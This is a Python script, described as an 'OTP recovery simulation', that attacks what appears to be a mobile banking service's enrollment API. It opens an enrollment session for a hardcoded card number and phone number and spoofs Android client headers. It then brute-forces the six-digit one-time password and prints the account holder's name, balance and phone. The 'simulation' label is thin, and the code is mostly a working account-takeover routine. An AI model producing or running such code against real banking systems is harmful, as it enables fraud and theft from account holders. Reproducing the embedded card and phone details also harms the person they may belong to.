import requests
import time

BASE_URL = "baridimob.postes3dz:443"
REAL_HEADERS = {
    "Accept": "application/json, application/*+json",
    "Spec-Revision": "29200428",
    "Platform": "android",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)",
    "Content-Type": "application/x-www-form-urlencoded"
}

def initiate_simulation(card_num, phone):
    print(f"[*] Initiating Simulation for Card: {card_num}")
    url = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"
    payload = {
        "language": "en", "locale": "en_US", "timeZone": "GMT+02:00",
        "param.ext_phone": phone,
        "param.ext_cardNumber": card_num,
        "param.mb_model": "SIMULATION",
        "localeSource": "failed",
        "stamp": "sim_stamp"
    }
    
    try:
        resp = requests.post(url, headers=REAL_HEADERS, data=payload)
        if resp.status_code == 200 and "otpId" in resp.json().get("data", {}):
            otp_id = resp.json()['data']['otpId']
            print(f"[+] Enrollment Started. Session OTP ID: {otp_id}")
            return otp_id
    except Exception as e:
        print(f"[!] Connection Error: {e}")
    
    return None

def try_otp(otp_id, otp_code):
    url = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"
    payload = {
        "language": "en", "locale": "en_US", 
        "param.int_otpId": otp_id,
        "param.int_otp": str(otp_code),
        "param.mb_deviceId": "sim_device",
        "localeSource": "failed"
    }
    resp = requests.post(url, headers=REAL_HEADERS, data=payload)
    if resp.status_code == 200:
        return resp.json()
    return None

def brute_force_recovery(otp_id, start_hint):
    start_range = max(0, start_hint - 50)
    end_range = start_hint + 50
    
    print(f"\n[*] Starting Recovery Scan...")
    print(f"    Scanning range: {start_range} -> {end_range}")
    
    for guess in range(start_range, end_range + 1):
        otp_str = f"{guess:06d}"
        print(f"\r    > Trying: {otp_str}", end="")
        
        result = try_otp(otp_id, otp_str)
        if result:
            print(f"\n\n[+] SUCCESS! OTP FOUND: {otp_str}")
            return result
        
        time.sleep(0.01) # fast simulation
        
    print("\n[-] Failed to find OTP in range.")
    return None

def main():
    print("=== OTP RECOVERY SIMULATION ===")
    
    # Hardcoded simulation target from api.log data
    TARGET_CARD = "6280703143363791"
    TARGET_PHONE = "0793 192373"
    
    # 1. Start Session
    otp_id = initiate_simulation(TARGET_CARD, TARGET_PHONE)
    if not otp_id:
        print("[!] Failed to start session. Is mock_server running?")
        return

    # 2. Get User Input (The "Leak")
    print(f"\n[?] Please check the server logs for the generated OTP.")
    print("    Then enter a number close to it (e.g., if it's 123456, enter 123400)")
    
    try:
        hint_input = input("Enter Approximation Hint > ").strip()
        hint = int(hint_input)
        
        # 3. Attack
        data = brute_force_recovery(otp_id, hint)
        
        if data:
            print("\n" + "="*40)
            print("RECOVERED ACCOUNT INFORMATION")
            print("="*40)
            info = data.get('recovered_info', {})
            print(f"Name:    {info.get('name')}")
            print(f"Balance: {info.get('balance')}")
            print(f"Phone:   {info.get('phone')}")
            print("="*40)
            
    except ValueError:
        print("[!] Invalid input. Please enter a number.")

if __name__ == "__main__":
    main()
